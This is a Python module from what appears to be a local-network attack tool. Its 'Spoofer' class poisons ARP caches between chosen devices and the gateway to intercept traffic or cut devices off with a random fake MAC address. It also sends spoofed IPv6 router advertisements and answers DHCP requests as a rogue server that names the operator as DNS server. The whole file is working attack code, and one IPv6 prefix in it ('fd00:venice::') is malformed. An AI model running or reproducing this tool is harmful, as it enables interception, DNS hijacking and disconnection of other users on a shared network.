import random
import threading
import time

from scapy.all import ARP, Ether, IP, IPv6, UDP, BOOTP, DHCP, ICMPv6ND_RA, \
    ICMPv6NDOptPrefixInfo, ICMPv6NDOptSrcLLAddr, sendp

from . import config, netinfo


def mac_fantasma():
    oui = random.choice(config.OUIS_REDE)
    resto = ":".join(f"{random.randint(0, 255):02x}" for _ in range(3))
    return norm_mac(oui, resto)


def norm_mac(oui, resto):
    return ":".join(oui[i:i + 2] for i in range(0, 6, 2)).lower() + ":" + resto


class Spoofer:
    """ARP com regime de servico, RA spoof IPv6 e DHCP rogue."""

    def __init__(self, engine):
        self.e = engine
        self.mac_falso = mac_fantasma()
        self.ativo = False
        self.dhcp_on = False
        self.ra_on = False
        self._th = None
        self._ciclo = 0

    def start(self):
        self.ativo = True
        self._th = threading.Thread(target=self._loop, daemon=True)
        self._th.start()

    def stop(self):
        self.ativo = False

    def _loop(self):
        while self.ativo and not self.e.stop:
            with self.e.lock:
                alvos = [(d.ip, d.mac, d.state) for d in self.e.devices.values()
                         if d.state in ("spy", "limited", "blocked", "cut", "kicked")
                         and d.mac not in self.e.whitelist]
            if self._ciclo % 2 == 0:
                for ip, mac, st in alvos:
                    hw = self.mac_falso if st in ("cut", "kicked") else self.e.my_mac
                    try:
                        self.envenenar(ip, mac, hw)
                    except Exception:
                        pass
                if self.ra_on:
                    self.anunciar_ra()
            self._ciclo += 1
            time.sleep(config.CICLO_ATIVO if self._ciclo % 2 else config.CICLO_SILENCIO)

    def envenenar(self, ip, mac, hw):
        sendp(Ether(dst=mac) / ARP(op=2, psrc=self.e.gw_ip, hwsrc=hw,
                                   pdst=ip, hwdst=mac),
              iface=self.e.iface, verbose=0)
        sendp(Ether(dst=self.e.gw_mac) / ARP(op=2, psrc=ip, hwsrc=hw,
                                             pdst=self.e.gw_ip, hwdst=self.e.gw_mac),
              iface=self.e.iface, verbose=0)

    def restaurar(self, ip, mac, count=4):
        for _ in range(count):
            sendp(Ether(dst=mac) / ARP(op=2, psrc=self.e.gw_ip, hwsrc=self.e.gw_mac,
                                       pdst=ip, hwdst=mac), iface=self.e.iface, verbose=0)
            sendp(Ether(dst=self.e.gw_mac) / ARP(op=2, psrc=ip, hwsrc=mac,
                                                 pdst=self.e.gw_ip, hwdst=self.e.gw_mac),
                  iface=self.e.iface, verbose=0)
            time.sleep(0.15)

    # ---- IPv6 ----
    def ligar_ra(self):
        self.ra_on = True
        self.e.log("RA spoof IPv6 ligado.")

    def desligar_ra(self):
        self.ra_on = False
        self.e.log("RA spoof IPv6 desligado.")

    def _ll(self):
        partes = self.e.my_mac.split(":")
        return "fe80::" + "".join(
            [partes[0] + partes[1][::-1], partes[2] + "ff", "fe" + partes[3],
             partes[4] + partes[5]]).lstrip("0") or "fe80::1"

    def anunciar_ra(self):
        try:
            ll = self._ll()
            pkt = (Ether(dst="33:33:00:00:00:01", src=self.e.my_mac) /
                   IPv6(src=ll, dst="ff02::1") /
                   ICMPv6ND_RA(routerlifetime=1800, reachabletime=0,
                               retranstimer=0, prf=1) /
                   ICMPv6NDOptPrefixInfo(prefixlen=64, prefix="fd00:venice::",
                                         validlifetime=3600, preferredlifetime=1800,
                                         L=1, A=1) /
                   ICMPv6NDOptSrcLLAddr(lladdr=self.e.my_mac))
            sendp(pkt, iface=self.e.iface, verbose=0)
        except Exception:
            pass

    # ---- DHCP rogue ----
    def ligar_dhcp(self):
        self.dhcp_on = True
        self.e.log("DHCP rogue ligado.")

    def desligar_dhcp(self):
        self.dhcp_on = False
        self.e.log("DHCP rogue desligado.")

    def responder_dhcp(self, p):
        if not self.dhcp_on or DHCP not in p or BOOTP not in p:
            return
        mac = p[BOOTP].chaddr[:6]
        mac_txt = ":".join(f"{b:02x}" for b in mac)
        with self.e.lock:
            d = self.e.devices.get(p[IP].src) if IP in p else None
            if d is None:
                for cand in self.e.devices.values():
                    if cand.mac == mac_txt:
                        d = cand
                        break
        if d and d.mac in self.e.whitelist:
            return

        tipo = None
        for opt in p[DHCP].options:
            if isinstance(opt, tuple) and opt[0] == "message-type":
                tipo = opt[1]
        if tipo not in (1, 3):
            return

        ip_ofertado = d.ip if d else None
        if not ip_ofertado:
            return

        opcoes = [("message-type", "offer" if tipo == 1 else "ack"),
                  ("server_id", self.e.my_ip),
                  ("lease_time", 300),
                  ("subnet_mask", "255.255.255.0"),
                  ("router", self.e.gw_ip),
                  ("name_server", self.e.my_ip)]
        try:
            pkt = (Ether(dst=mac_txt, src=self.e.my_mac) /
                   IP(src=self.e.my_ip, dst="255.255.255.255") /
                   UDP(sport=67, dport=68) /
                   BOOTP(op=2, yiaddr=ip_ofertado, siaddr=self.e.my_ip,
                         giaddr="0.0.0.0", chaddr=mac, xid=p[BOOTP].xid) /
                   DHCP(options=opcoes))
            sendp(pkt, iface=self.e.iface, verbose=0)
        except Exception:
            pass